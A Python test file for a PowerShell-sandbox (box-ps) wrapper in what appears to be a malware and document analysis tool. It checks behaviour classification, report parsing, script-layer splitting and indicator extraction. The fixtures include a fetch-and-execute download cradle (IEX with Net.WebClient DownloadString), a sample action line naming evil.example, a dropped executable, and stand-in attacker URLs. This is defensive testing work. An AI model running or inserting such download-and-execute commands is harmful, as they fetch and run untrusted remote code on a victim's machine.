"""Tests for the box-ps PowerShell-sandbox wrapper (graceful without pwsh)."""

from __future__ import annotations

import json

from docutracex.parsers import boxps


def test_unavailable_without_provisioning(monkeypatch) -> None:
    monkeypatch.setattr(boxps.settings, "pwsh_executable", lambda: None)
    monkeypatch.setattr(boxps.settings, "boxps_script", lambda: None)
    assert boxps.boxps_status()["available"] is False
    res = boxps.analyze("Invoke-WebRequest http://x")
    assert res["available"] is False and res["findings"] == []
    assert res["error"] and "provision" in res["error"]


def test_classify_behaviours() -> None:
    assert boxps._classify("network download")[0] == "boxps_network"
    assert boxps._classify("code_execution start_process")[0] == "boxps_exec"
    assert boxps._classify("file_system writeallbytes")[0] == "boxps_file"
    assert boxps._classify("reflection assembly load")[0] == "boxps_inject"
    assert boxps._classify("nothing interesting") is None


def test_load_report_parses_actions_and_layers(tmp_path) -> None:
    out = tmp_path / "out"
    out.mkdir()
    (out / "layers.ps1").write_text("IEX (New-Object Net.WebClient).DownloadString('http://x')")
    (out / "report.json").write_text(json.dumps({
        "Actions": [
            {"Behaviors": ["network"], "Line": "DownloadString http://evil.example"},
            {"Behaviors": ["file_system"], "Line": "WriteAllBytes drop.exe"},
        ]
    }))
    report = boxps._load_report(out)
    assert len(report["actions"]) == 2
    assert len(report["layers"]) == 1 and "DownloadString" in report["layers"][0]
    assert report["raw"]["Actions"][0]["Behaviors"] == ["network"]


def _written(*scripts: str) -> str:
    """layers.ps1 as box-ps writes it."""
    line = "*" * 100
    return "".join(f"{line}\r\n$FAKE_LOOP__ = 0\n\n{s}\n\r\n{line}\r\n\n" for s in scripts)


def test_layers_are_the_scripts_it_ran_not_the_one_it_was_given() -> None:
    given = "IEX \"Write-Host hola; IEX 'Get-Date'\""
    assert boxps.split_layers(_written(given)) == []
    assert boxps.split_layers(_written(given, "Write-Host hola; IEX 'Get-Date'", "Get-Date", "Get-Date ")) == [
        "Write-Host hola; IEX 'Get-Date'", "Get-Date"]
    assert boxps.split_layers("Get-Date") == ["Get-Date"] and boxps.split_layers("") == []


def test_a_script_with_no_layers_leaves_no_stage(tmp_path, monkeypatch) -> None:
    """The frame box-ps writes around the script is not a new script: it was one stage inside another, up to the limit."""
    from docutracex.parsers import powershell
    code = "$u = 'https://descargas.example/f.txt'\nInvoke-WebRequest $u -OutFile f.txt\n"
    monkeypatch.setattr(powershell.boxps, "boxps_status", lambda: {"available": True})

    def ran(*layers: str):  # noqa: ANN202
        got = {"available": True, "actions": [], "iocs": [], "findings": [], "error": None, "layers": list(layers)}
        monkeypatch.setattr(powershell.boxps, "analyze", lambda c, loc="": got)
        f = tmp_path / "f.ps1"
        f.write_text(code, encoding="utf-8")
        (tmp_path / "extracted").mkdir(exist_ok=True)
        r = powershell.analyze(f, tmp_path / "extracted", {}, fallback=True, fallback_text=code)
        assert r["scripts"]
        return [st["text"] for s in r["scripts"] for st in s["decoded_stages"] if st.get("sink") == "box-ps"]

    monkeypatch.setattr("docutracex.appsettings.sandbox_wanted", lambda *a: True)
    assert ran() == [] and ran(code.replace("\n", "\r\n\r\n")) == []
    assert ran("Get-Date", "Get-Process") == ["Get-Date", "Get-Process"]


def test_what_it_had_done_when_its_time_was_over(tmp_path) -> None:
    d = tmp_path / "working_7"
    d.mkdir()
    (d / "layers.ps1").write_text(_written("IEX 'Get-Date'", "Get-Date"), encoding="utf-8")
    one = json.dumps({"Behaviors": ["network"], "Line": "Invoke-WebRequest https://descargas.example/f.txt"})
    (d / "actions.json").write_text(f'{one},\n{one},\n{one[:30]}', encoding="utf-8")
    r = boxps._unfinished(tmp_path)
    assert r["layers"] == ["Get-Date"] and [a["Behaviors"] for a in r["actions"]] == [["network"]] * 2
    assert boxps._unfinished(tmp_path / "none")["actions"] == []


def test_the_indicators_are_what_the_lists_hold_not_their_names(tmp_path, monkeypatch) -> None:
    """box-ps gives two lists by name: the names were shown as if they were addresses, in every script."""
    raw = {"PotentialIndicators": {
        "file_system": ["/C_DRIVE/Users/victim/AppData/Local/Temp/factura.exe", "/tmp/x"],
        "network": ["http://198.51.100.23/a.ps1", "198.51.100.23", "http://198.51.100.23/a.ps1", "198.51.100.2", "cdn.example"]}}
    assert boxps.indicators(raw) == [
        {"kind": "network", "value": "http://198.51.100.23/a.ps1"}, {"kind": "network", "value": "198.51.100.2"},
        {"kind": "network", "value": "cdn.example"},
        {"kind": "file", "value": "C:\\Users\\victim\\AppData\\Local\\Temp\\factura.exe"}, {"kind": "file", "value": "/tmp/x"}]
    empty = {"PotentialIndicators": {"file_system": [], "network": []}}
    assert boxps.indicators(empty) == boxps.indicators({}) == boxps.indicators(None) == boxps.indicators({"PotentialIndicators": None}) == []
    assert boxps.indicators({"PotentialIndicators": {"network": "http://one.example/"}}) == [{"kind": "network", "value": "http://one.example/"}]

    from docutracex.parsers import powershell
    monkeypatch.setattr(powershell.boxps, "boxps_status", lambda: {"available": True})
    monkeypatch.setattr("docutracex.appsettings.sandbox_wanted", lambda *a: True)
    (tmp_path / "extracted").mkdir()
    f = tmp_path / "f.ps1"
    f.write_text("Write-Host hola\n", encoding="utf-8")
    for given, events in ((empty, []), (raw, ["address in the script"] * 3 + ["path in the script"] * 2)):
        ind = boxps.indicators(given)
        got = {"available": True, "actions": [], "iocs": [i["value"] for i in ind], "indicators": ind, "findings": [],
               "error": None, "layers": []}
        monkeypatch.setattr(powershell.boxps, "analyze", lambda c, loc="", got=got: got)
        r = powershell.analyze(f, tmp_path / "extracted", {}, fallback=True, fallback_text="Write-Host hola\n")
        seen = ((r["scripts"][0].get("resolution") or {}).get("sandbox") or {}).get("events", [])
        assert [e["what"] for e in seen] == events
